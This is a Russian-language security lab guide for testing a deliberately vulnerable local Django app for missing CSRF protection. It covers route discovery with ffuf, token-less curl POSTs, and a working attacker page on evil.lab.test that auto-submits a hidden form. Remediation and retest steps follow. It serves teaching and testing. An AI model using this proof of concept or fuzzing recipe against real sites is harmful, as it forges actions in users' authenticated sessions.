# LAB-03 — Отсутствие CSRF-защиты изменяющего endpoint (CWE-352)

В Blackbox сначала обнаружить изменяющую операцию через интерфейс и HTTP history. Адрес изолированного лабораторного обработчика не раскрывается до завершения discovery; его регистрация дополнительно проверяется на Whitebox-этапе.
**Порядок:** Blackbox → Whitebox → remediation → retest

## 1. Цель

Проверить, можно ли изменить состояние сессии аутентифицированного пользователя запросом без CSRF-токена, а затем отдельно установить, возможна ли отправка такого запроса с другого сайта с учётом браузерных cookie-политик. Эти две проверки нельзя смешивать.

## 2. Подготовка

**Общая подготовка Kali, запуск уязвимого overlay, synthetic accounts и cookie sessions:** [KALI-QUICKSTART.md](KALI-QUICKSTART.md). Выполните разделы 1–4 перед аутентифицированными проверками; для анонимных LAB cookie jar не требуется.


Локальный vulnerable overlay и синтетический пользователь `lab_dast_reader`. Для браузерного PoC используйте два локальных sibling-hostname: `app.lab.test` (приложение) и `evil.lab.test` (страница атакующего). Они имеют разные origins, но один schemeful site; поэтому cookie с `SameSite=Lax` отправляется на same-site POST, если Origin-проверка отсутствует. Это демонстрирует реальную CSRF-цепочку в модели скомпрометированного sibling-subdomain, а не произвольного внешнего сайта.

## 3. Blackbox — разведка изменяющих операций из Kali

### 3.0 Самостоятельное обнаружение HTTP-маршрута до проверки уязвимости

На этом этапе endpoint ещё неизвестен. Не копируйте путь из разделов эксплуатации и не отправляйте запросы на предполагаемый маршрут. Сначала соберите фактическую поверхность приложения: HTML-ссылки, form actions, подключённые ресурсы и результаты ограниченного content discovery. Весь поиск ниже ограничен локальным vulnerable overlay на TCP 8001.

```bash
curl -sS -D lab-recon-root.headers -o lab-recon-root.html http://127.0.0.1:8001/
head -n 1 lab-recon-root.headers
grep -Eo '(href|src|action)="[^"]+"' lab-recon-root.html | sort -u
curl -sS -D lab-recon-robots.headers -o lab-recon-robots.txt http://127.0.0.1:8001/robots.txt
curl -sS -D lab-recon-sitemap.headers -o lab-recon-sitemap.xml http://127.0.0.1:8001/sitemap.xml
printf '%s\n' '_lab' 'api' 'control' 'library' 'accounts' > lab-route-prefixes.txt
printf '%s\n' 'admin' 'redirect' 'csrf' 'idor' 'rce' 'cve' 'sqli' 'upload' > lab-route-groups.txt
printf '%s\n' 'change-state' 'playlists' 'evaluate' 'nltk-model' 'requests-redirect' 'mime' 'django-truncatechars-html' > lab-route-actions.txt
ffuf -w lab-route-prefixes.txt:P -w lab-route-groups.txt:G -u 'http://127.0.0.1:8001/P/G/' -mode clusterbomb -mc all -fc 404 -rate 5 -t 5 -of json -o lab-recon-two-level.json
ffuf -w lab-route-prefixes.txt:P -w lab-route-groups.txt:G -w lab-route-actions.txt:A -u 'http://127.0.0.1:8001/P/G/A/' -mode clusterbomb -mc all -fc 404 -rate 5 -t 5 -of json -o lab-recon-three-level.json
jq -r '.results[] | [.status, .url, .length] | @tsv' lab-recon-two-level.json lab-recon-three-level.json | sort -u
```

Сопоставьте найденные пути с назначением этой LAB по названию ресурса, форме, параметрам и HTTP-методу. Для каждой кандидатной страницы/формы выполните обычный пользовательский workflow в браузере Kali и подтвердите запрос в DevTools → Network; CLI-альтернатива — повторить только уже обнаруженный безопасный GET через `curl -i`. Если маршрут не появился в HTML, robots/sitemap, опубликованной API-схеме или результатах ffuf, это означает, что Blackbox discovery пока не установил его адрес: не подменяйте этот результат заранее известным URL. Зафиксируйте источник каждого обнаружения и только после подтверждения переходите к профильной проверке. Для закрытых/непубликуемых лабораторных маршрутов отдельно отметьте ограничение Blackbox и подтвердите фактическую регистрацию маршрута на Whitebox-этапе через Django URL resolver.

### 3.1 Обнаружение workflow

    curl -sS -i  "http://127.0.0.1:8001/"

Откройте приложение в обычном браузере Kali и просмотрите DevTools → Network; Burp Proxy — необязательная альтернатива. Пройдите регистрацию/вход и доступные пользовательские операции. Найдите реальные POST/PUT/PATCH/DELETE/fetch запросы, которые меняют состояние; не начинайте с заранее известного lab URL. Для CLI-инвентаризации начните с видимых ссылок/форм, API-документации и ограниченного content discovery по корню приложения:

```bash
curl -sS -i "http://127.0.0.1:8001/"
curl -sS "http://127.0.0.1:8001/" | grep -Eo '(href|action)="[^"]+"' | sort -u
curl -sS -i "http://127.0.0.1:8001/api/docs/"
curl -sS -i "http://127.0.0.1:8001/api/v1/openapi.json"
test -r /usr/share/seclists/Discovery/Web-Content/common.txt
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u "http://127.0.0.1:8001/FUZZ" -mc all -fc 404 -rate 5 -t 5
```

ffuf здесь только формирует список кандидатов на локальном стенде; каждый путь и HTTP-метод подтверждайте отдельным curl -i после наблюдения в интерфейсе. Не считайте GET-кандидат изменяющей операцией. Для каждого фактического запроса сохраните URL, метод, Content-Type и имена полей, не сохраняя cookie/token values.

### 3.2 Сбор baseline

1. Для каждой обнаруженной операции записать URL, метод, Content-Type, имена полей, наличие и атрибуты cookie (без значений), CSRF header/form field, статус и ожидаемое изменение. После обнаружения операции в DevTools выполните безопасный GET главной страницы и сохраните заголовки:

   ```bash
   curl -sS -D lab03-surface.headers -o lab03-surface.html -b reader.cookies http://127.0.0.1:8001/
   grep -iE '^(HTTP/|content-type:|set-cookie:|allow:)' lab03-surface.headers
   ```

   Не публикуйте значения Set-Cookie. Запишите только имена cookie и атрибуты Secure, HttpOnly, SameSite, Path.

2. Выбрать обратимую операцию над синтетическим значением в собственной тестовой сессии. Для этой LAB используется фиксированный marker, который не содержит пользовательских данных:

   ```bash
   printf '%s\n' 'LAB-CSRF-CLI-PROOF'
   ```

   Не заменяйте marker реальным пользовательским значением и не используйте операцию с необратимым эффектом.

3. Зафиксировать исходный запрос и ответ, а также проверить, что сессия принадлежит подготовленной тестовой учётной записи. Команда сохраняет ответ baseline для синтетического значения:

   ```bash
   curl -sS -D lab03-csrf-baseline.headers -o lab03-csrf-baseline.json -b reader.cookies -X POST --data-urlencode 'value=LAB-CSRF-CLI-PROOF' http://127.0.0.1:8001/_lab/csrf/change-state/
   head -n 1 lab03-csrf-baseline.headers
   cat lab03-csrf-baseline.json
   ```

   В текущем уязвимом профиле ожидается HTTP 200 и JSON с changed=true и отправленным marker. Зафиксируйте фактический ответ; не считайте этот шаг доказательством CSRF, пока не выполнен отдельный контроль без токена.

4. Проверить поведение при отсутствии токена в штатном запросе. Удалять только CSRF header/form field; cookie сессии и остальные параметры оставить неизменными. В этой LAB токен намеренно не передаётся:

   ```bash
   curl -sS -D lab03-csrf-no-token.headers -o lab03-csrf-no-token.json -b reader.cookies -X POST --data-urlencode 'value=LAB-CSRF-NO-TOKEN' http://127.0.0.1:8001/_lab/csrf/change-state/
   head -n 1 lab03-csrf-no-token.headers
   cat lab03-csrf-no-token.json
   ```

   Положительный результат для уязвимого fixture — сервер принял POST и вернул changed=true без CSRF-токена. Запрос без cookie не заменяет этот контроль: он проверяет аутентификацию, а не CSRF.

5. Сравнить HTTP response и фактическое состояние до/после. Один same-origin fetch без токена сам по себе не доказывает межсайтовую эксплуатацию, если браузер/endpoint имеет дополнительные механизмы защиты. Команда фиксирует целостность артефактов и отличия ответов:

   ```bash
   diff -u lab03-csrf-baseline.json lab03-csrf-no-token.json || true
   sha256sum lab03-csrf-baseline.headers lab03-csrf-baseline.json lab03-csrf-no-token.headers lab03-csrf-no-token.json
   ```

   Отдельно оцените cross-site достижимость в браузере с учётом SameSite и Origin/Referer. Same-origin POST без токена подтверждает отсутствие токенной проверки на fixture, но не доказывает автоматически, что браузер отправит cookie с чужого сайта.

### 3.3 Подтверждение браузерной CSRF-цепочки

CLI-запрос без токена доказывает отсутствие token enforcement, но браузерный PoC должен дополнительно показать, что аутентификационная cookie автоматически отправляется при запросе с другого Origin. Для этого используется same-site sibling-subdomain сценарий: `evil.lab.test` отправляет HTML form на `app.lab.test`. Порты и hostname различаются, значит Origin различается; регистрируемый site остаётся `lab.test`, поэтому браузер отправляет cookie с `SameSite=Lax`.

На Docker-хосте в `.env` добавьте `app.lab.test` в `DJANGO_ALLOWED_HOSTS`, сохранив уже заданные значения. Не меняйте `LAB_BIND_ADDRESS` и не публикуйте порт в WAN. Получите адрес привязки стенда:

```powershell
$LAB_HOST_IP = (Get-Content .env | Where-Object { $_ -match '^LAB_BIND_ADDRESS=' } | Select-Object -First 1) -replace '^LAB_BIND_ADDRESS=', ''
if (-not $LAB_HOST_IP) { throw 'LAB_BIND_ADDRESS is missing from .env' }
Write-Host "LAB_HOST_IP=$LAB_HOST_IP"
```

Перезапустите overlay после изменения `.env`:

```powershell
docker compose -f compose.yaml -f compose.vulnerable.yaml up -d --force-recreate web proxy
docker compose -f compose.yaml -f compose.vulnerable.yaml ps
```

В Kali создайте локальные имена. Введите значение `LAB_HOST_IP`, напечатанное PowerShell; для Kali на том же компьютере укажите `127.0.0.1`. Для отдельной VM используйте только host-only IPv4:

```bash
read -rp 'LAB_HOST_IP from the Docker host: ' LAB_HOST_IP
printf '%s app.lab.test\\n127.0.0.1 evil.lab.test\\n' "$LAB_HOST_IP" | sudo tee -a /etc/hosts
getent hosts app.lab.test evil.lab.test
curl -sS -i http://app.lab.test:8001/healthz/
```

Откройте в браузере Kali `http://app.lab.test:8001/accounts/login/` и войдите как `lab_dast_reader`, используя временный пароль из KALI-QUICKSTART. Убедитесь, что вход завершился успешно. Не используйте cookie jar другого пользователя.

Создайте страницу атакующего с автоматической отправкой только синтетического маркера:

```bash
cat > lab03-csrf.html <<'HTML'
<!doctype html>
<meta charset="utf-8">
<title>LAB-03 same-site cross-origin CSRF proof</title>
<form id="csrf" action="http://app.lab.test:8001/_lab/csrf/change-state/" method="POST">
  <input type="hidden" name="value" value="LAB-CSRF-CROSS-ORIGIN-MARKER">
</form>
<script>document.getElementById("csrf").submit();</script>
HTML
python3 -m http.server 8002 --bind 127.0.0.1
```

Не закрывая сервер, откройте в том же браузерном профиле `http://evil.lab.test:8002/lab03-csrf.html`. Браузер должен перейти на ответ приложения с JSON `changed=true` и `LAB-CSRF-CROSS-ORIGIN-MARKER`. В DevTools → Network откройте POST и подтвердите одновременно:

- Request URL — `http://app.lab.test:8001/_lab/csrf/change-state/`;
- Request Origin — `http://evil.lab.test:8002`, то есть он отличается от Origin приложения;
- Request Cookie содержит сессионную cookie `lab_dast_reader` (значение не копировать);
- response — HTTP 200 и `changed=true`.

Это полноценное подтверждение CSRF для same-site sibling-origin threat model при отключённом CSRF middleware. Если cookie не отправлена или ответ перенаправлен на login, не записывайте браузерную эксплуатацию как успешную: проверьте hostname mapping, cookie Domain/SameSite и тот же browser profile. Остановите локальный сервер сочетанием Ctrl+C.

### Командный сценарий: разведка форм и изменяющих операций

```bash
curl -sS -i http://127.0.0.1:8001/
curl -sS -i http://127.0.0.1:8001/accounts/login/
curl -sS -i http://127.0.0.1:8001/accounts/register/
curl -sS http://127.0.0.1:8001/ | grep -Ein '<form|method=|action=|csrfmiddlewaretoken'
```

**Пояснение каждой команды:**

- `curl -sS -i http://127.0.0.1:8001/` — Отправляет GET запрос на `http://127.0.0.1:8001/`. `-sS` скрывает progress meter, но показывает сетевые ошибки; `-i` включает HTTP status и response headers в вывод.
- `curl -sS -i http://127.0.0.1:8001/accounts/login/` — Отправляет GET запрос на `http://127.0.0.1:8001/accounts/login/`. `-sS` скрывает progress meter, но показывает сетевые ошибки; `-i` включает HTTP status и response headers в вывод.
- `curl -sS -i http://127.0.0.1:8001/accounts/register/` — Отправляет GET запрос на `http://127.0.0.1:8001/accounts/register/`. `-sS` скрывает progress meter, но показывает сетевые ошибки; `-i` включает HTTP status и response headers в вывод.
- `curl -sS http://127.0.0.1:8001/ | grep -Ein '<form|method=|action=|csrfmiddlewaretoken'` — Отправляет GET запрос на `http://127.0.0.1:8001/`. `-sS` скрывает progress meter, но показывает сетевые ошибки.


В этой лабораторной работе изменяющий fixture endpoint фиксирован: `POST /_lab/csrf/change-state/`. Он не является утверждением, что такой маршрут присутствует в обычном пользовательском интерфейсе.


### 3.4 Blackbox-гипотеза и модель браузера

Гипотеза подтверждается двумя независимыми доказательствами: POST без токена принят из CLI и браузерный POST с другого Origin отправил аутентификационную cookie из same-site sibling-subdomain. `SameSite=Lax` не блокирует same-site cross-origin form submission; отключённый `CsrfViewMiddleware` не отклоняет несовпадающий Origin. Это не следует обобщать на произвольный cross-site домен: там cookie policy может блокировать сессию.
### 3.5 Эксплуатация уязвимости в Blackbox

Выполните state-changing POST от имени отдельной тестовой учётной записи без CSRF-токена. Значение marker синтетическое и ограничено сессией LAB.

```bash
curl -sS -D lab03-exploit.headers -o lab03-exploit.json -b reader.cookies -X POST --data-urlencode 'value=LAB-CSRF-EXPLOIT-MARKER' http://127.0.0.1:8001/_lab/csrf/change-state/
head -n 1 lab03-exploit.headers
grep -F '"changed": true' lab03-exploit.json
grep -F 'LAB-CSRF-EXPLOIT-MARKER' lab03-exploit.json
```

HTTP 200 и marker подтверждают успешную браузерную CSRF-цепочку из другого Origin при same-site sibling-subdomain модели. Приложите HAR/скриншот Network с замаскированным Cookie value, но сохраните Origin и факт наличия cookie. Не используйте чужие сессии и реальные изменяющие операции.


## 4. Whitebox — первопричина

1. Проверьте фактический `MIDDLEWARE` и наличие `django.middleware.csrf.CsrfViewMiddleware`. Выполните в PowerShell из корня репозитория:

```powershell
rg -n "CsrfViewMiddleware|csrf_exempt|insecure_csrf_state_change|lab_csrf_value" config transfer
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python manage.py shell -c "from django.conf import settings; print('CSRF_MIDDLEWARE=', 'django.middleware.csrf.CsrfViewMiddleware' in settings.MIDDLEWARE); print('ROOT_URLCONF=', settings.ROOT_URLCONF)"
```

**Пояснение каждой команды:**

- `rg -n "CsrfViewMiddleware|csrf_exempt|insecure_csrf_state_change|lab_csrf_value" config transfer` — `rg` рекурсивно ищет указанное выражение по файлам исходного кода.
- `docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python manage.py shell -c "from django.conf import settings; print('CSRF_MIDDLEWARE=', 'django.middleware.csrf.CsrfViewMiddleware' in settings.MIDDLEWARE); print('ROOT_URLCONF=', settings.ROOT_URLCONF)"` — Команда Docker Compose управляет тестовым профилем. `-f` объединяет базовый Compose-файл с vulnerable overlay; `exec` запускает команду в работающем контейнере.


rg -n показывает места подключения/отключения middleware, декораторы исключения, обработчик и session marker; Django shell печатает только безопасные эффективные настройки.
2. Проследите URL до insecure_csrf_state_change. Команда показывает маршрут и view без вывода секретов:

   ```bash
   rg -n 'insecure_csrf_state_change|_lab/csrf/change-state' config transfer
   ```

3. Убедитесь, что view действительно меняет сессионное состояние. Найдите операции записи в session и маркерное поле:

   ```bash
   rg -n -C 4 'request\.session|lab_csrf_value|changed.*True|insecure_csrf_state_change' transfer
   ```

4. Проверьте декораторы csrf_exempt, ручную проверку Origin/Referer и CSRF cookie settings:

   ```bash
   rg -n -C 3 'csrf_exempt|CsrfViewMiddleware|CSRF_COOKIE|CSRF_TRUSTED_ORIGINS|HTTP_ORIGIN|HTTP_REFERER' config transfer
   ```

5. Сопоставьте Blackbox-запрос с конкретным view и настройками. Команды выводят цепочку маршрута и middleware из конфигурации:

   ```bash
   rg -n -C 3 'insecure_csrf_state_change|urlpatterns|MIDDLEWARE|CsrfViewMiddleware' config/vulnerable_urls.py config/settings_vulnerable.py transfer/vulnerable_views.py
   ```

   Не считайте отсутствие middleware достаточным доказательством для всех маршрутов, если есть отдельные проверки.

## 5. Повторяемый тест

```powershell
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python manage.py test transfer.tests.test_broken_lab.BrokenLabCsrfTests
```

**Пояснение каждой команды:**

- `docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python manage.py test transfer.tests.test_broken_lab.BrokenLabCsrfTests` — Команда Docker Compose управляет тестовым профилем. `-f` объединяет базовый Compose-файл с vulnerable overlay; `exec` запускает команду в работающем контейнере; `manage.py test` запускает указанный regression test.


Зафиксируйте фактический вывод. В тесте должны быть две ветки: vulnerable POST без токена проходит; контрольная конфигурация с middleware отклоняет запрос без токена и принимает с корректным токеном.

### Командный сценарий: POST без CSRF-токена и контроль сессии

```bash
curl -sS -D lab03-csrf.headers -o lab03-csrf.json -b reader.cookies -X POST --data-urlencode 'value=LAB-CSRF-CLI-PROOF' http://127.0.0.1:8001/_lab/csrf/change-state/
curl -sS -i -X POST --data-urlencode 'value=LAB-CSRF-NO-SESSION' http://127.0.0.1:8001/_lab/csrf/change-state/
```

**Пояснение каждой команды:**

- `curl -sS -D lab03-csrf.headers -o lab03-csrf.json -b reader.cookies -X POST --data-urlencode 'value=LAB-CSRF-CLI-PROOF' http://127.0.0.1:8001/_lab/csrf/change-state/` — Отправляет POST запрос на `http://127.0.0.1:8001/_lab/csrf/change-state/`. `-sS` скрывает progress meter, но показывает сетевые ошибки; `-D` сохраняет response headers в указанный файл; `-o` сохраняет response body в указанный файл; `-b` отправляет cookies из указанного cookie jar; `-X POST` задаёт метод POST; `--data-urlencode` URL-кодирует передаваемые поля.
- `curl -sS -i -X POST --data-urlencode 'value=LAB-CSRF-NO-SESSION' http://127.0.0.1:8001/_lab/csrf/change-state/` — Отправляет POST запрос на `http://127.0.0.1:8001/_lab/csrf/change-state/`. `-sS` скрывает progress meter, но показывает сетевые ошибки; `-i` включает HTTP status и response headers в вывод; `-X POST` задаёт метод POST; `--data-urlencode` URL-кодирует передаваемые поля.


Первый запрос должен вернуть HTTP 200 и JSON `{"changed":true,"value":"LAB-CSRF-CLI-PROOF"}`, хотя CSRF token не передан. Второй запрос без сессии должен перенаправляться на login. Браузерный PoC выше отдельно подтверждает автоматическую отправку cookie с другого Origin в same-site sibling-subdomain модели.


## 6. Оценка риска

- **CWE-352:** Cross-Site Request Forgery.
- Подтверждённое при успешном browser PoC: endpoint изменяет состояние без CSRF-токена; запрос с `evil.lab.test` имеет отличный Origin, но браузер отправляет cookie `SameSite=Lax` на `app.lab.test`.
- Threat model: скомпрометированный или контролируемый атакующим sibling-subdomain в том же site. Это не доказывает отправку cookie с произвольного внешнего site.
- Влияние: изменение состояния в рамках полномочий аутентифицированного пользователя.
- В отчёте отдельно фиксируются CLI token-bypass и browser cross-origin same-site PoC.

## 7. Рекомендации по устранению уязвимости и ретест

Включить CSRF middleware, убрать необоснованный `csrf_exempt`, использовать `{% csrf_token %}` и `X-CSRFToken` для AJAX, сохранять безопасные cookie attributes и origin validation. Повторить тот же браузерный PoC с `evil.lab.test`: POST без токена должен получить 403, а легитимная форма с токеном — успешный ответ. Одного 404 на защищённом URLconf недостаточно.

### Командный сценарий: Whitebox и retest защищённого маршрута

```powershell
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python manage.py shell -c "from django.conf import settings; print('CSRF_MIDDLEWARE_ENABLED=', any('CsrfViewMiddleware' in item for item in settings.MIDDLEWARE))"
curl.exe -sS -i -b reader.cookies -X POST --data-urlencode "value=LAB-CSRF-PROTECTED-ROUTE" http://127.0.0.1:8000/_lab/csrf/change-state/
```

**Пояснение каждой команды:**

- `docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python manage.py shell -c "from django.conf import settings; print('CSRF_MIDDLEWARE_ENABLED=', any('CsrfViewMiddleware' in item for item in settings.MIDDLEWARE))"` — Команда Docker Compose управляет тестовым профилем. `-f` объединяет базовый Compose-файл с vulnerable overlay; `exec` запускает команду в работающем контейнере.
- `curl.exe -sS -i -b reader.cookies -X POST --data-urlencode "value=LAB-CSRF-PROTECTED-ROUTE" http://127.0.0.1:8000/_lab/csrf/change-state/` — Отправляет POST запрос на `http://127.0.0.1:8000/_lab/csrf/change-state/`. `-sS` скрывает progress meter, но показывает сетевые ошибки; `-i` включает HTTP status и response headers в вывод; `-b` отправляет cookies из указанного cookie jar; `-X POST` задаёт метод POST; `--data-urlencode` URL-кодирует передаваемые поля.


В vulnerable profile middleware отсутствует. HTTP 404 на порту 8000 подтверждает только, что специальный LAB endpoint не опубликован в защищённом URLconf. Полноценный retest исправления требует включённого middleware и отдельной проверки реального state-changing view: POST без токена отклонён, штатная форма с токеном работает. Не называйте route isolation исправлением CSRF.


## 8. Материалы для отчётной документации

Сохранить карту state-changing endpoints, HTTP request/response до и после исправления, cookie attributes без значений, браузер/версию, вывод тестов и diff.

> На Blackbox-этапе исследованы [маршруты]. Запрос [метод/URL] без CSRF-токена вернул [фактический результат]. Отдельная браузерная проверка показала [передача/непередача cookie]. Whitebox-анализ выявил [настройку/view]. После исправления запрос без токена получил [статус], легитимный запрос с токеном — [статус].

## полный паспорт тест-кейса

### Сбор данных и заполнение паспорта по фактическому прогону

На Docker-хосте из корня checkout выполните:

```powershell
git branch --show-current
git rev-parse HEAD
Get-Date -Format o
docker compose -f compose.yaml -f compose.vulnerable.yaml ps
```

`git branch --show-current` фиксирует ветку (ожидается `broken`); `git rev-parse HEAD` даёт commit SHA для поля «Объект / версия»; `Get-Date -Format o` фиксирует дату/часовой пояс; `docker compose ... ps` подтверждает состояние сервисов. В Kali из каталога с доказательствами выполните:

```bash
sha256sum lab03-csrf.headers lab03-csrf.json
```

`sha256sum` вычисляет хэш каждого сохранённого HTTP-артефакта. В паспорт перенесите точные URL/методы из команд, ожидаемый результат — из критерия этого LAB, фактический — только из полученных ответов, а статус «подтверждено» ставьте лишь после положительного и отрицательного контроля. В «Доказательства» укажите имена файлов, SHA-256 и timestamp; cookie jars, пароли и секреты не прикладывайте. CVSS не выводите автоматически из CWE/CVE: до оценки фактического воздействия используйте NOT_SCORED.



| Поле | Заполняемые сведения |
|---|---|
| ID / название | LAB-03 — Отключение CSRF-защиты |
| Объект / версия | Playlist Bridge, broken, commit [SHA], локальный Compose |
| Методика | Blackbox-разведка → проверка гипотезы → Whitebox → исправление → retest |
| Точка входа | POST /_lab/csrf/change-state/; параметр value |
| CWE / CVE | CWE-352 / CVE отсутствует |
| OWASP WSTG | WSTG v4.2: WSTG-SESS-05 — Cross-Site Request Forgery. |
| MITRE ATT&CK | Не назначается автоматически: локальный PoC и CWE/CVE сами по себе не доказывают конкретную технику ATT&CK; указывать технику только при совпадении с фактически наблюдавшимся поведением. |
| CVSS | Не оценивалось для демонстрационного session marker: фактический бизнес-ущерб зависит от конкретного state-changing действия; для реального endpoint рассчитать CVSS 3.1/4.0 отдельно |
| Актив / CIA | [сессионное состояние; фактическое влияние на целостность] |
| Предусловия / роль | [аутентификация, наличие сессии, browser/cookie attributes, привилегии] |
| Инструменты и версии | [браузер DevTools, curl; Burp — необязательный инструмент, браузер и версии] |
| Разведка | [state-changing routes, baseline, токены, cookie attributes] |
| Гипотеза | [сервер принимает state-changing запрос без токена] |
| Шаги | [точные same-origin и cross-origin шаги отдельно] |
| Контрольный сценарий | [POST с корректным токеном и ожидаемое изменение] |
| Ожидаемый результат | [ответ vulnerable endpoint без токена; отдельно браузерная достижимость] |
| Фактический результат | [HTTP status, изменённое состояние, факт отправки cookie] |
| Доказательства | [request/response, browser trace, cookie attributes без значений, timestamp, SHA-256] |
| Статус | [token check bypass подтверждён? cross-site exploit подтверждён отдельно?] |
| Whitebox-причина | [MIDDLEWARE, csrf_exempt, view, ручные проверки] |
| Влияние CIA | C: не подтверждено; I: изменяется только тестовое значение сессии; A: не подтверждено. Для бизнес-операции оценить отдельно |
| Границы | [same-origin acceptance не равна подтверждённой CSRF-эксплуатации] |
| Риск | [вероятность, влияние, используемая шкала и обоснование] |
| Исправление | Включить CsrfViewMiddleware, убрать необоснованный csrf_exempt, корректно передавать токен |
| Retest | [без токена 403; с токеном успешный ответ; cross-site проверка] |
| Регрессия | [штатные формы/AJAX работают] |
| Итог | [фактический вывод в пределах доказанного] |

**Шаблон описания результата:** «В LAB-03 проверено изменение состояния POST-запросом без CSRF-токена. Blackbox-результат: [факты]. Отдельная браузерная проверка установила [отправку/неотправку cookie]. Whitebox выявил [первопричина]. CWE-352. После исправления запрос без токена вернул [статус], запрос с корректным токеном — [статус]».

**Приложения:** E-01 карта state-changing маршрутов; E-02 обезличенные HTTP exchanges; E-03 browser trace и cookie attributes; E-04 diff/commit; E-05 тесты и retest. Указать дату, SHA-256 и назначение каждого артефакта.

## Очистка локальных evidence-файлов

Удалите HTTP evidence текущей LAB. Общий `reader.cookies` создан KALI-QUICKSTART и используется другими LAB — не удаляйте его здесь:

```bash
rm -f lab-recon-root.headers lab-recon-root.html lab-recon-robots.headers lab-recon-robots.txt lab-recon-sitemap.headers lab-recon-sitemap.xml lab-recon-two-level.json lab-recon-three-level.json lab-route-prefixes.txt lab-route-groups.txt lab-route-actions.txt lab03-surface.headers lab03-surface.html lab03-csrf-baseline.headers lab03-csrf-baseline.json lab03-csrf-no-token.headers lab03-csrf-no-token.json lab03-exploit.headers lab03-exploit.json lab03-csrf.headers lab03-csrf.json
```
